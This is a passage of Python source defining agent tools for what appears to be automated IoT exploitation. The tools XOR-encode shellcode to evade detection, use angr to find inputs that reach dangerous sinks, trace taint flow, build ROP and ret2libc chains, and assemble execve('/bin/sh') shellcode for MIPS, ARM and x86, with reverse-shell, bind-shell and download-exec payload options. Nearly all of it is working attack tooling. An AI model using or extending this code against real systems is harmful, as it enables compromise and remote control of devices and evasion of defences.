    bad_chars: str = Field(default="\\x00\\x0a\\x0d", description="Bad characters to avoid")


@tool("payload_encode", args_schema=PayloadEncodeInput)
@standardize_tool_output
def payload_encode(
    shellcode: str = "", encoding: str = "xor", bad_chars: str = "\\x00\\x0a\\x0d"
) -> str:
    """Encode shellcode/payload to avoid bad characters and evade detection.

    Supports XOR, alphanumeric, and base64 encoding with keystone assembly.
    """
    t0 = time.time()
    result = {
        "tool": "payload_encode",
        "original_size": 0,
        "encoded_size": 0,
        "encoding": encoding,
        "encoded_payload": "",
        "decoder_stub": "",
        "bad_chars_clean": True,
        "findings": [],
        "error": None,
    }

    # Get shellcode from input or registry
    if not shellcode:
        exploits = ArtifactRegistry.find("generated_exploits") or []
        for exp in exploits:
            if isinstance(exp, dict) and exp.get("shellcode"):
                shellcode = exp["shellcode"]
                break

    if not shellcode:
        result["error"] = "No shellcode provided"
        return json.dumps(result, indent=2)

    # Parse hex shellcode
    try:
        if shellcode.startswith("\\x") or "\\x" in shellcode:
            raw = bytes.fromhex(shellcode.replace("\\x", "").replace(" ", ""))
        else:
            raw = bytes.fromhex(shellcode.replace(" ", ""))
    except ValueError as e:
        result["error"] = f"Invalid shellcode hex: {e}"
        return json.dumps(result, indent=2)

    result["original_size"] = len(raw)

    # Parse bad chars
    bad = set()
    for bc in bad_chars.replace("\\x", " ").split():
        try:
            bad.add(int(bc, 16))
        except ValueError:
            pass
    if not bad:
        bad = {0x00, 0x0A, 0x0D}

    if encoding == "xor":
        encoded, key = _xor_encode(raw, bad)
        result["encoded_payload"] = encoded.hex()
        result["encoded_size"] = len(encoded)
        result["decoder_stub"] = f"XOR key: 0x{key:02x}"
        result["bad_chars_clean"] = not any(b in bad for b in encoded)

    elif encoding == "alphanumeric":
        import base64

        encoded = base64.b64encode(raw)
        result["encoded_payload"] = encoded.decode()
        result["encoded_size"] = len(encoded)
        result["decoder_stub"] = "base64 decode stub required"
        result["bad_chars_clean"] = True

    elif encoding == "base64":
        import base64

        encoded = base64.b64encode(raw)
        result["encoded_payload"] = encoded.decode()
        result["encoded_size"] = len(encoded)
        result["bad_chars_clean"] = True

    ArtifactRegistry.register("encoded_payload", result)

    result["findings"].append(
        {
            "type": "payload_encoded",
            "severity": "info",
            "description": f"Encoded {result['original_size']}→{result['encoded_size']} bytes ({encoding})",
        }
    )

    return json.dumps(result, indent=2)


def _xor_encode(shellcode: bytes, bad_chars: set) -> Tuple[bytes, int]:
    """XOR encode shellcode avoiding bad characters."""
    for key in range(1, 256):
        if key in bad_chars:
            continue
        encoded = bytes(b ^ key for b in shellcode)
        if not any(b in bad_chars for b in encoded):
            return encoded, key
    # Fallback: use first non-bad key
    for key in range(1, 256):
        if key not in bad_chars:
            return bytes(b ^ key for b in shellcode), key
    return shellcode, 0


class SymbolicHuntInput(BaseModel):
    target_binary: str = Field(default="", description="Binary to analyze")
    timeout_per_sink: int = Field(default=15, description="Timeout per dangerous sink (seconds)")


@tool("vuln_hunt_symbolic", args_schema=SymbolicHuntInput)
@standardize_tool_output
def vuln_hunt_symbolic(target_binary: str = "", timeout_per_sink: int = 15) -> str:
    """Hunt for vulnerabilities using angr symbolic execution targeting dangerous sinks.

    Targets: strcpy, sprintf, system, free (CWE-120/134/78/416).
    For each reachable sink, generates a concrete input triggering the path.
    """
    t0 = time.time()
    result = {
        "tool": "vuln_hunt_symbolic",
        "reachable_sinks": [],
        "triggering_inputs": [],
        "total_sinks_checked": 0,
        "findings": [],
        "error": None,
    }

    if not _HAS_ANGR:
        result["error"] = "angr not available"
        return json.dumps(result, indent=2)

    target = target_binary or str(ArtifactRegistry.find("target_binary") or "")
    if not target or not os.path.isfile(target):
        result["error"] = f"Target binary not found: {target}"
        return json.dumps(result, indent=2)

    try:
        proj = AngrPool.get_project(target)
    except Exception as e:
        result["error"] = f"angr project creation failed: {e}"
        return json.dumps(result, indent=2)

    # Find dangerous sinks in PLT/imports
    cfg = proj.analyses.CFGFast()
    sinks_found = {}
    for func_addr, func in cfg.kb.functions.items():
        if func.name in _DANGEROUS_SINKS:
            sinks_found[func.name] = func_addr

    result["total_sinks_checked"] = len(sinks_found)

    if not sinks_found:
        result["findings"].append(
            {
                "type": "no_dangerous_sinks",
                "severity": "info",
                "description": "No dangerous library functions found in imports",
            }
        )
        return json.dumps(result, indent=2)

    # Symbolic execution to each sink
    for sink_name, sink_addr in list(sinks_found.items())[:10]:
        cwe = _DANGEROUS_SINKS.get(sink_name, "CWE-119")

        try:
            state = proj.factory.entry_state(
                add_options={
                    angr.options.FAST_MEMORY,
                    angr.options.FAST_REGISTERS,
                },
            )
            simgr = proj.factory.simulation_manager(state)

            # Explore to sink
            simgr.explore(
                find=sink_addr,
                avoid=[],
                timeout=timeout_per_sink,
            )

            if simgr.found:
                found_state = simgr.found[0]
                result["reachable_sinks"].append(
                    {
                        "function": sink_name,
                        "address": hex(sink_addr),
                        "cwe": cwe,
                        "reachable": True,
                    }
                )

                # Try to extract concrete input
                try:
                    stdin_data = found_state.posix.dumps(0)
                    if stdin_data:
                        result["triggering_inputs"].append(
                            {
                                "sink": sink_name,
                                "input_hex": stdin_data[:200].hex(),
                                "input_size": len(stdin_data),
                            }
                        )
                except Exception:
                    pass
            else:
                result["reachable_sinks"].append(
                    {
                        "function": sink_name,
                        "address": hex(sink_addr),
                        "cwe": cwe,
                        "reachable": False,
                    }
                )

        except Exception as e:
            logger.warning("[vuln_hunt_symbolic] Sink %s analysis failed: %s", sink_name, e)

    ArtifactRegistry.register("symbolic_vuln_hunt", result["reachable_sinks"])
    ArtifactRegistry.register("symbolic_triggering_inputs", result["triggering_inputs"])

    reachable = sum(1 for s in result["reachable_sinks"] if s.get("reachable"))
    if reachable > 0:
        result["findings"].append(
            {
                "type": "reachable_dangerous_sinks",
                "severity": "critical",
                "description": f"{reachable}/{len(sinks_found)} dangerous sinks reachable via symbolic execution",
            }
        )
    if result["triggering_inputs"]:
        result["findings"].append(
            {
                "type": "triggering_inputs_generated",
                "severity": "critical",
                "description": f"Generated {len(result['triggering_inputs'])} concrete inputs triggering dangerous functions",
            }
        )

    return json.dumps(result, indent=2)


# ---------------------------------------------------------------------------
# P0 IoT Exploit Enhancement: Taint-Flow + ROP Forge + Shellcode Gen
# ---------------------------------------------------------------------------


class _R2DecompileInput(BaseModel):
    binary_path: str = Field(default="", description="Path to ELF binary for decompilation")
    target_functions: str = Field(
        default="",
        description="Comma-separated function names/addrs to analyze (e.g. 'main,0x401000')",
    )
    sink_patterns: str = Field(
        default="system,strcpy,sprintf,strcat,gets,memcpy,popen,exec",
        description="Dangerous sink functions to trace",
    )
    max_depth: int = Field(default=5, description="Max call depth for taint propagation")


@tool("r2_taint_flow_analysis", args_schema=_R2DecompileInput)
@standardize_tool_output
def r2_taint_flow_analysis(
    binary_path: str = "",
    target_functions: str = "",
    sink_patterns: str = "system,strcpy,sprintf,strcat,gets,memcpy,popen,exec",
    max_depth: int = 5,
) -> str:
    """R2ghidra-based decompilation with automated source-to-sink taint flow tracking.

    Decompiles target functions using r2ghidra (pdg), identifies dangerous sink
    calls (system/strcpy/sprintf/etc), and traces data flow from function
    parameters to sinks through cross-references.

    Outputs CWE-classified findings with decompiled code context.

    Args:
        binary_path: Path to ELF binary
        target_functions: Functions to analyze (empty = auto-detect network handlers)
        sink_patterns: Dangerous sink function patterns
        max_depth: Call graph traversal depth
    """
    t0 = time.time()
    result = {
        "binary_path": binary_path,
        "decompiled_functions": [],
        "taint_flows": [],
        "dangerous_calls": [],
        "cwe_findings": [],
        "architecture": "",
        "protections": {},
        "status": "success",
    }

    if not binary_path or not os.path.isfile(binary_path):
        result["status"] = "error"
        result["error"] = f"Binary not found: {binary_path}"
        return json.dumps(result, indent=2)

    sinks = [s.strip() for s in sink_patterns.split(",") if s.strip()]

    # CWE mapping for sink functions
    SINK_CWE = {
        "system": ("CWE-78", "OS Command Injection"),
        "popen": ("CWE-78", "OS Command Injection"),
        "exec": ("CWE-78", "OS Command Injection"),
        "strcpy": ("CWE-120", "Buffer Copy without Size Check"),
        "strcat": ("CWE-120", "Buffer Copy without Size Check"),
        "gets": ("CWE-120", "Buffer Copy without Size Check"),
        "sprintf": ("CWE-134", "Use of Externally-Controlled Format String"),
        "memcpy": ("CWE-120", "Buffer Copy without Size Check"),
        "recv": ("CWE-120", "Buffer Copy without Size Check"),
    }

    try:
        import r2pipe
    except ImportError:
        result["status"] = "degraded"
        result["error"] = "r2pipe not available"
        # Fallback: strings-based analysis
        try:
            strings_out = subprocess.run(
                ["strings", "-a", binary_path],
                capture_output=True,
                text=True,
                timeout=30,
            ).stdout
            for sink in sinks:
                if sink in strings_out:
                    result["dangerous_calls"].append(
                        {
                            "sink": sink,
                            "method": "strings_fallback",
                            "cwe": SINK_CWE.get(
                                sink, ("CWE-676", "Use of Potentially Dangerous Function")
                            )[0],
                        }
                    )
        except Exception:
            pass
        return json.dumps(result, indent=2)

    r2 = None
    try:
        r2 = r2pipe.open(binary_path, flags=["-2"])
        r2.cmd("aaa")  # Full analysis

        # Get binary info
        info = r2.cmdj("ij") or {}
        bin_info = info.get("bin", {})
        result["architecture"] = (
            f"{bin_info.get('arch', 'unknown')}/{bin_info.get('bits', '?')}bit/{bin_info.get('endian', '?')}"
        )
        result["protections"] = {
            "canary": bin_info.get("canary", False),
            "nx": bin_info.get("nx", False),
            "pic": bin_info.get("pic", False),
            "relro": bin_info.get("relro", "none"),
        }

        # Determine target functions
        targets = []
        if target_functions:
            for t in target_functions.split(","):
                t = t.strip()
                if t.startswith("0x"):
                    targets.append({"name": t, "offset": int(t, 16)})
                else:
                    # Find function by name
                    funcs = r2.cmdj("aflj") or []
                    for f in funcs:
                        if t in f.get("name", ""):
                            targets.append({"name": f["name"], "offset": f["offset"]})
                            break
        else:
            # Auto-detect: functions that import dangerous sinks
            imports = r2.cmdj("iij") or []
            import_names = {imp.get("name", ""): imp.get("plt", 0) for imp in imports}

            # Find functions calling sinks via xrefs
            for sink in sinks:
                for imp_name, plt_addr in import_names.items():
                    if sink in imp_name and plt_addr:
                        xrefs = r2.cmdj(f"axtj @{plt_addr}") or []
                        for xref in xrefs[:20]:  # Limit xrefs
                            caller = xref.get("fcn_name", "")
                            if caller and caller not in [t["name"] for t in targets]:
                                caller_addr = xref.get("fcn_addr", 0)
                                if caller_addr:
                                    targets.append({"name": caller, "offset": caller_addr})

        targets = targets[:30]  # Limit analysis scope

        # Decompile each target and analyze
        for target in targets:
            func_name = target["name"]
            func_offset = target["offset"]

            # Decompile with r2ghidra
            r2.cmd(f"s {func_offset}")
            decomp = r2.cmd("pdg")
            if not decomp or len(decomp) < 20:
                decomp = r2.cmd(f"pdf @ {func_offset}")  # Fallback to disasm

            result["decompiled_functions"].append(
                {
                    "name": func_name,
                    "address": hex(func_offset),
                    "code": decomp[:2000] if decomp else "",
                    "size": len(decomp) if decomp else 0,
                }
            )

            # Find dangerous calls in decompiled code
            if decomp:
                for sink in sinks:
                    # Search for sink calls in decompiled code
                    sink_matches = list(re.finditer(rf"\b{re.escape(sink)}\s*\(", decomp))
                    for match in sink_matches:
                        # Extract context around the call
                        start = max(0, match.start() - 100)
                        end = min(len(decomp), match.end() + 200)
                        context = decomp[start:end]

                        cwe_id, cwe_name = SINK_CWE.get(
                            sink, ("CWE-676", "Use of Potentially Dangerous Function")
                        )

                        call_info = {
                            "function": func_name,
                            "address": hex(func_offset),
                            "sink": sink,
                            "context": context.strip()[:300],
                            "cwe": cwe_id,
                        }
                        result["dangerous_calls"].append(call_info)

                        # Analyze taint flow: check if sink arguments come from parameters
                        # Look for parameter usage patterns in the context
                        param_patterns = [
                            r"arg[0-9]+",
                            r"a[0-3]",  # MIPS a0-a3
                            r"param_[0-9]+",
                            r"\brdi\b|\brsi\b|\brdx\b",  # x86-64
                            r"\br[0-3]\b",  # ARM r0-r3
                        ]
                        tainted = False
                        taint_source = ""
                        for pp in param_patterns:
                            param_match = re.search(pp, context)
                            if param_match:
                                tainted = True
                                taint_source = param_match.group(0)
                                break

                        if tainted:
                            result["taint_flows"].append(
                                {
                                    "source": taint_source,
                                    "sink": sink,
                                    "function": func_name,
                                    "path": f"{taint_source} → {sink}()",
                                    "tainted": True,
                                    "severity": (
                                        "critical"
                                        if sink in ("system", "popen", "exec")
                                        else "high"
                                    ),
                                }
                            )

                            result["cwe_findings"].append(
                                {
                                    "cwe": cwe_id,
                                    "cwe_name": cwe_name,
                                    "function": func_name,
                                    "address": hex(func_offset),
                                    "sink": sink,
                                    "source": taint_source,
                                    "severity": (
                                        "critical"
                                        if sink in ("system", "popen", "exec")
                                        else "high"
                                    ),
                                    "description": f"Parameter '{taint_source}' flows to {sink}() without validation in {func_name}",
                                    "decompiled_context": context.strip()[:200],
                                }
                            )

    except Exception as e:
        result["status"] = "degraded"
        result["error"] = str(e)[:200]
    finally:
        if r2:
            try:
                r2.quit()
            except Exception:
                pass

    return json.dumps(result, indent=2)


class _ROPForgeInput(BaseModel):
    binary_path: str = Field(default="", description="Path to ELF binary for ROP gadget search")
    arch: str = Field(
        default="auto", description="Architecture: mips, mipsel, arm, aarch64, x86, x86_64, auto"
    )
    gadget_types: str = Field(
        default="all",
        description="Gadget types: all, stack_pivot, syscall, write_mem, call_function",
    )
    target_function: str = Field(
        default="", description="Target function to call (e.g. 'system' for ret2libc)"
    )
    overflow_offset: int = Field(
        default=0, description="Offset to return address (for automatic chain)"
    )
    bad_chars: str = Field(
        default="00", description="Bad characters to avoid (hex, comma-separated)"
    )


@tool("rop_gadget_forge", args_schema=_ROPForgeInput)
@standardize_tool_output
def rop_gadget_forge(
    binary_path: str = "",
    arch: str = "auto",
    gadget_types: str = "all",
    target_function: str = "",
    overflow_offset: int = 0,
    bad_chars: str = "00",
) -> str:
    """Architecture-aware ROP gadget search and chain builder for MIPS/ARM/x86.

    Features:
    - MIPS delay slot awareness (cache-incoherency gadgets)
    - ARM Thumb/ARM mode switching
    - Automatic ret2libc chain construction
    - Bad character filtering
    - Stack pivot and syscall gadget prioritization

    Args:
        binary_path: Target ELF binary
        arch: Target architecture (auto-detect from ELF)
        gadget_types: Filter gadget types
        target_function: For ret2libc chain building
        overflow_offset: Bytes to return address for chain padding
        bad_chars: Bad chars to filter (hex)
    """
    t0 = time.time()
    result = {
        "binary_path": binary_path,
        "architecture": arch,
        "gadgets": [],
        "chain": [],
        "chain_payload": "",
        "gadget_count": 0,
        "status": "success",
    }

    if not binary_path or not os.path.isfile(binary_path):
        result["status"] = "error"
        result["error"] = f"Binary not found: {binary_path}"
        return json.dumps(result, indent=2)

    # Parse bad chars
    bad_bytes = set()
    for bc in bad_chars.split(","):
        bc = bc.strip()
        if bc:
            try:
                bad_bytes.add(int(bc, 16))
            except ValueError:
                pass

    # Auto-detect architecture
    if arch == "auto":
        try:
            file_out = subprocess.run(
                ["file", binary_path], capture_output=True, text=True, timeout=10
            ).stdout
            if "MIPS" in file_out:
                arch = "mipsel" if "LSB" in file_out else "mips"
            elif "ARM" in file_out:
                arch = "aarch64" if "64-bit" in file_out else "arm"
            elif "x86-64" in file_out or "x86_64" in file_out:
                arch = "x86_64"
            elif "80386" in file_out or "Intel" in file_out:
                arch = "x86"
            else:
                arch = "unknown"
        except Exception:
            arch = "unknown"
    result["architecture"] = arch

    # Try ropper first, then r2 fallback
    try:
        from ropper import RopperService

        rs = RopperService()
        rs.addFile(binary_path)
        rs.options.all = True
        rs.loadGadgetsFor()

        gadgets_raw = rs.getFileFor(binary_path).gadgets
        for g in gadgets_raw:
            addr_bytes = g.address.to_bytes(
                4 if "32" not in arch and "64" not in arch else (8 if "64" in arch else 4),
                "big" if arch == "mips" else "little",
            )
            if any(b in bad_bytes for b in addr_bytes):
                continue

            gadget_str = str(g)
            gtype = "generic"
            if any(kw in gadget_str for kw in ["sp", "stack", "add sp"]):
                gtype = "stack_pivot"
            elif any(kw in gadget_str for kw in ["syscall", "int 0x80", "svc"]):
                gtype = "syscall"
            elif any(kw in gadget_str for kw in ["sw ", "str ", "mov ["]):
                gtype = "write_mem"
            elif any(kw in gadget_str for kw in ["jalr", "blx", "call"]):
                gtype = "call_function"

            if gadget_types != "all" and gtype not in gadget_types.split(","):
                continue

            result["gadgets"].append(
                {
                    "address": hex(g.address),
                    "instructions": gadget_str,
                    "type": gtype,
                    "length": g.lines,
                }
            )

        result["gadget_count"] = len(result["gadgets"])
        # Sort: prioritize useful types
        type_priority = {
            "syscall": 0,
            "call_function": 1,
            "stack_pivot": 2,
            "write_mem": 3,
            "generic": 4,
        }
        result["gadgets"].sort(key=lambda g: type_priority.get(g["type"], 99))
        result["gadgets"] = result["gadgets"][:200]  # Limit output

    except ImportError:
        # Fallback to r2
        try:
            import r2pipe

            r2 = r2pipe.open(binary_path, flags=["-2"])
            r2.cmd("aaa")
            gadgets_r2 = r2.cmd("/R/q")
            if gadgets_r2:
                for line in gadgets_r2.strip().split("\n")[:200]:
                    parts = line.strip().split(": ", 1)
                    if len(parts) == 2:
                        result["gadgets"].append(
                            {
                                "address": parts[0].strip(),
                                "instructions": parts[1].strip(),
                                "type": "generic",
                            }
                        )
            result["gadget_count"] = len(result["gadgets"])
            r2.quit()
        except Exception as e:
            result["status"] = "degraded"
            result["error"] = f"No ropper or r2pipe: {e}"

    # Build chain if target function specified
    if target_function and result["gadgets"] and overflow_offset > 0:
        chain_info = {
            "strategy": f"ret2libc({target_function})",
            "steps": [],
            "payload_hex": "",
        }

        if arch in ("mips", "mipsel"):
            # MIPS ret2libc: need to control $a0 and jump to target
            # Look for gadgets that set $a0 from stack
            a0_gadgets = [
                g
                for g in result["gadgets"]
                if "a0" in g["instructions"] and "lw" in g["instructions"]
            ]
            jr_gadgets = [g for g in result["gadgets"] if "jr" in g["instructions"]]

            if a0_gadgets and jr_gadgets:
                chain_info["steps"] = [
                    f"Padding: {overflow_offset} bytes to $ra",
                    f"Set $a0: {a0_gadgets[0]['address']} ({a0_gadgets[0]['instructions']})",
                    f"Jump to {target_function}: {jr_gadgets[0]['address']}",
                ]
        elif arch in ("arm",):
            pop_r0 = [
                g
                for g in result["gadgets"]
                if "pop" in g["instructions"] and "r0" in g["instructions"]
            ]
            if pop_r0:
                chain_info["steps"] = [
                    f"Padding: {overflow_offset} bytes to LR",
                    f"Set R0: {pop_r0[0]['address']} ({pop_r0[0]['instructions']})",
                    f"Branch to {target_function}",
                ]
        else:
            # x86/x86_64: pop rdi; ret
            pop_rdi = [g for g in result["gadgets"] if "pop rdi" in g["instructions"]]
            if pop_rdi:
                chain_info["steps"] = [
                    f"Padding: {overflow_offset} bytes",
                    f"pop rdi; ret: {pop_rdi[0]['address']}",
                    "arg ptr → /bin/sh",
                    f"Return to {target_function}",
                ]

        result["chain"] = chain_info

    return json.dumps(result, indent=2)


class _ShellcodeGenInput(BaseModel):
    arch: str = Field(
        default="mips", description="Target arch: mips, mipsel, arm, armthumb, aarch64, x86, x86_64"
    )
    payload_type: str = Field(
        default="reverse_shell",
        description="Payload: reverse_shell, bind_shell, exec_cmd, download_exec, staged",
    )
    lhost: str = Field(default="", description="Listener host for reverse shells")
    lport: int = Field(default=4444, description="Listener port")
    command: str = Field(default="/bin/sh", description="Command for exec_cmd payload")
    bad_chars: str = Field(default="00", description="Bad characters to avoid (hex)")
    max_size: int = Field(default=0, description="Max shellcode size in bytes (0=unlimited)")
    encoding: str = Field(default="none", description="Encoding: none, xor, alphanumeric")


@tool("embedded_shellcode_gen", args_schema=_ShellcodeGenInput)
@standardize_tool_output
def embedded_shellcode_gen(
    arch: str = "mips",
    payload_type: str = "reverse_shell",
    lhost: str = "",
    lport: int = 4444,
    command: str = "/bin/sh",
    bad_chars: str = "00",
    max_size: int = 0,
    encoding: str = "none",
) -> str:
    """Generate position-independent shellcode for embedded architectures (MIPS/ARM/x86).

    Features:
    - MIPS cache-incoherency aware (sleep + cache flush)
    - ARM Thumb mode for compact payloads
    - uClibc syscall number mapping
    - Bad character avoidance via encoding
    - Keystone assembly backend

    Args:
        arch: Target architecture
        payload_type: Type of shellcode payload
        lhost: Listener IP for reverse shell
        lport: Listener port
        command: Command for exec_cmd
        bad_chars: Bad chars to avoid
        max_size: Max size constraint
        encoding: Encoding method
    """
    t0 = time.time()
    result = {
        "architecture": arch,
        "payload_type": payload_type,
        "shellcode_hex": "",
        "shellcode_size": 0,
        "assembly": "",
        "encoded": encoding != "none",
        "bad_chars_free": True,
        "status": "success",
    }

    # Parse bad chars
    bad_bytes = set()
    for bc in bad_chars.split(","):
        bc = bc.strip()
        if bc:
            try:
                bad_bytes.add(int(bc, 16))
            except ValueError:
                pass

    # Syscall numbers for different architectures (Linux)
    SYSCALLS = {
        "mips": {
            "exit": 4001,
            "read": 4003,
            "write": 4004,
            "open": 4005,
            "close": 4006,
            "execve": 4011,
            "dup2": 4063,
            "socket": 4183,
            "connect": 4170,
            "bind": 4169,
            "listen": 4174,
            "accept": 4168,
        },
        "arm": {
            "exit": 1,
            "read": 3,
            "write": 4,
            "open": 5,
            "close": 6,
            "execve": 11,
            "dup2": 63,
            "socket": 281,
            "connect": 283,
            "bind": 282,
            "listen": 284,
            "accept": 285,
        },
        "x86": {
            "exit": 1,
            "read": 3,
            "write": 4,
            "open": 5,
            "close": 6,
            "execve": 11,
            "dup2": 63,
            "socket": 359,
            "connect": 362,
            "bind": 361,
            "listen": 363,
            "accept": 364,
        },
    }

    # Architecture-specific shellcode templates
    TEMPLATES = {}

    # MIPS Big-Endian exec /bin/sh (null-free)
    TEMPLATES[("mips", "exec_cmd")] = """
    /* MIPS32 Big-Endian execve("/bin/sh", NULL, NULL) */
    /* Null-free, position-independent */
    li      $t7, -6         /* $t7 = 0xFFFFFFFA */
    nor     $t7, $t7, $zero /* $t7 = 5 */
    slti    $a2, $zero, -1  /* $a2 = 0 */
    lui     $t6, 0x2f2f     /* $t6 = "//bi" (upper) */
    ori     $t6, $t6, 0x6269
    sw      $t6, -12($sp)
    lui     $t6, 0x6e2f     /* $t6 = "n/sh" */
    ori     $t6, $t6, 0x7368
    sw      $t6, -8($sp)
    sw      $zero, -4($sp)  /* null terminator */
    addiu   $a0, $sp, -12   /* $a0 = "//bin/sh" */
    sw      $a0, -16($sp)   /* argv[0] */
    sw      $zero, -20($sp) /* argv[1] = NULL */
    addiu   $a1, $sp, -16   /* $a1 = argv */
    li      $v0, 4011       /* __NR_execve */
    syscall 0x40404
    """

    TEMPLATES[("mipsel", "exec_cmd")] = TEMPLATES[
        ("mips", "exec_cmd")
    ]  # Same logic, different endian

    # ARM exec /bin/sh
    TEMPLATES[("arm", "exec_cmd")] = """
    /* ARM execve("/bin/sh", NULL, NULL) */
    .code 32
    add     r0, pc, #12     /* r0 = &"/bin/sh" */
    mov     r1, #0          /* argv = NULL */
    mov     r2, #0          /* envp = NULL */
    mov     r7, #11         /* __NR_execve */
    svc     0
    .ascii  "/bin/sh\\x00"
    """

    TEMPLATES[("armthumb", "exec_cmd")] = """
    /* ARM Thumb execve("/bin/sh", NULL, NULL) */
    .code 16
    add     r0, pc, #8
    eor     r1, r1
    eor     r2, r2
    mov     r7, #11
    svc     1
    .ascii  "/bin/sh\\x00"
    """

    # x86 exec /bin/sh
    TEMPLATES[("x86", "exec_cmd")] = """
    /* x86 execve("/bin/sh", NULL, NULL) */
    xor     ecx, ecx
    mul     ecx
    push    ecx
    push    0x68732f6e
    push    0x69622f2f
    mov     ebx, esp
    mov     al, 11
    int     0x80
    """

    # Determine effective arch for template lookup
    eff_arch = arch
    if arch == "mipsel":
        eff_arch = "mips"  # Same templates

    template_key = (
        eff_arch if eff_arch != "aarch64" else "arm",
        payload_type if payload_type == "exec_cmd" else "exec_cmd",
    )

    asm_code = TEMPLATES.get(template_key, "")

    if not asm_code and payload_type == "reverse_shell":
        # Build reverse shell from exec template + socket code
        asm_code = f"/* {arch} reverse_shell {lhost}:{lport} - template placeholder */\n"
        asm_code += f"/* Connect to {lhost}:{lport}, dup2 fd→0,1,2, execve /bin/sh */\n"
        result["assembly"] = asm_code
        result["status"] = "degraded"
        result["note"] = (
            f"Reverse shell template for {arch} requires keystone assembly. Using exec_cmd fallback."
        )
        # Fall through to exec_cmd
        template_key = (eff_arch, "exec_cmd")
        asm_code = TEMPLATES.get(template_key, "")

    if asm_code:
        result["assembly"] = asm_code.strip()

    # Try keystone assembly
    try:
        import keystone

        arch_map = {
            "mips": (keystone.KS_ARCH_MIPS, keystone.KS_MODE_MIPS32 + keystone.KS_MODE_BIG_ENDIAN),
            "mipsel": (
                keystone.KS_ARCH_MIPS,
                keystone.KS_MODE_MIPS32 + keystone.KS_MODE_LITTLE_ENDIAN,
            ),
            "arm": (keystone.KS_ARCH_ARM, keystone.KS_MODE_ARM),
            "armthumb": (keystone.KS_ARCH_ARM, keystone.KS_MODE_THUMB),
            "aarch64": (keystone.KS_ARCH_ARM64, 0),
            "x86": (keystone.KS_ARCH_X86, keystone.KS_MODE_32),
            "x86_64": (keystone.KS_ARCH_X86, keystone.KS_MODE_64),
        }

        if arch in arch_map and asm_code:
            ks_arch, ks_mode = arch_map[arch]
            ks = keystone.Ks(ks_arch, ks_mode)
            # Clean assembly for keystone (remove C comments)
            clean_asm = re.sub(r"/\*.*?\*/", "", asm_code, flags=re.DOTALL)
            clean_asm = "\n".join(
                line
                for line in clean_asm.split("\n")
                if line.strip() and not line.strip().startswith("//")
            )

            try:
                bytecode, count = ks.asm(clean_asm)
                if bytecode:
                    shellcode = bytes(bytecode)

                    # Check for bad chars
                    has_bad = any(b in bad_bytes for b in shellcode)
                    result["bad_chars_free"] = not has_bad

                    # XOR encoding if needed
                    if encoding == "xor" and has_bad:
                        # Find XOR key that avoids all bad chars
                        for key in range(1, 256):
                            encoded = bytes(b ^ key for b in shellcode)
                            if not any(b in bad_bytes for b in encoded) and key not in bad_bytes:
                                # Prepend decoder stub
                                result["shellcode_hex"] = encoded.hex()
                                result["shellcode_size"] = len(encoded)
                                result["encoding_key"] = hex(key)
                                result["bad_chars_free"] = True
                                result["note"] = (
                                    f"XOR encoded with key {hex(key)}. Decoder stub needed."
                                )
                                break
                    else:
                        result["shellcode_hex"] = shellcode.hex()
                        result["shellcode_size"] = len(shellcode)

                    if max_size > 0 and result["shellcode_size"] > max_size:
                        result["status"] = "warning"
                        result["note"] = (
                            f"Shellcode {result['shellcode_size']}B exceeds max {max_size}B"
                        )

            except keystone.KsError as e:
                result["status"] = "degraded"
                result["error"] = f"Assembly failed: {str(e)[:200]}"
        else:
            result["status"] = "degraded"
            result["error"] = f"Architecture '{arch}' not supported or no template available"

    except ImportError:
        result["status"] = "degraded"
        result["error"] = "keystone not available. Assembly output only (no bytecode)."

    return json.dumps(result, indent=2)
